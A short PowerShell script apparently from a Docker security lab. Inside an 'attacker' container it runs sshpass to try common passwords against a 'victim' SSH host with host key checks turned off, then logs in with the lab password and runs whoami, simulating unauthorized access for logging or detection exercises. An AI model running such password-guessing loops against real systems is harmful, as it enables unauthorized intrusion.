Write-Host "Simulating unauthorized SSH attempts (failed + one success)..." -ForegroundColor Yellow

$script = @'
set -e
for pw in password 123456 qwerty wrongpass; do
  echo "Trying password: $pw"
  sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 labuser@victim -p 22 "exit 0" || true
done
echo "Trying correct password..."
sshpass -p "Lab123!" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 labuser@victim -p 22 "whoami" || true
'@

docker exec attacker bash -lc $script

Write-Host "Unauthorized access simulation finished." -ForegroundColor Green


